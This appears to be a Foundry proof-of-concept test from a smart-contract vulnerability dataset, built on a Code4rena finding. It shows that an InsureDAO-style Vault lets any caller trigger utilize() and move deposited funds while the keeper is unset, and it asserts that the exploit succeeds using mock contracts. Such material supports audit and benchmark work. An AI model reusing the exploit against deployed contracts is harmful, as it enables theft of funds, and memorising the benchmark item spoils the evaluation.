// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-01-insure__H1
// Bug: Vault.utilize() skips the keeper access-control check when keeper == address(0), allowing any caller to move funds to controller.
// Test: Deposits funds into Vault via a listed market, then calls utilize() as an unauthorized attacker and asserts funds are transferred to controller.
pragma solidity ^0.8.7;

import {Vm} from "forge-std/Vm.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {Vault} from "../../contracts/code4rena/2022-01-insure/H1_Vault/Vault.sol";

contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (msg.sender != from) {
            allowance[from][msg.sender] -= amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockRegistry {
    mapping(address => bool) public listed;

    function setListed(address m, bool v) external {
        listed[m] = v;
    }

    function isListed(address m) external view returns (bool) {
        return listed[m];
    }
}

contract MockOwnership {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }
}

contract MockController {
    uint256 public earned;

    function earn(address, uint256 amount) external {
        earned += amount;
    }

    function withdraw(address, uint256) external {}

    function valueAll() external view returns (uint256) {
        return earned;
    }

    function migrate(address) external {}
}

contract VaultPocTest is StdAssertions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    MockToken token;
    MockRegistry registry;
    MockOwnership ownership;
    MockController controller;
    Vault vault;

    address owner = address(0xA11CE);
    address market = address(0xBEEF);
    address depositor = address(0xCAFE);
    address attacker = address(0xBAD);

    function setUp() public {
        token = new MockToken();
        registry = new MockRegistry();
        ownership = new MockOwnership(owner);
        controller = new MockController();

        vault = new Vault(
            address(token),
            address(registry),
            address(controller),
            address(ownership)
        );

        registry.setListed(market, true);

        token.mint(depositor, 1000e18);
        vm.prank(depositor);
        token.approve(address(vault), 1000e18);

        vm.prank(market);
        vault.addValue(1000e18, depositor, depositor);
    }

    function test_utilize_anyoneCanUtilizeWhenKeeperZero() public {
        assertEq(vault.keeper(), address(0));
        assertEq(vault.balance(), 1000e18);
        assertEq(token.balanceOf(address(controller)), 0);

        vm.prank(attacker);
        uint256 utilized = vault.utilize();

        assertEq(utilized, 1000e18);
        assertEq(vault.balance(), 0);
        assertEq(token.balanceOf(address(controller)), 1000e18);
        assertEq(controller.earned(), 1000e18);
    }
}
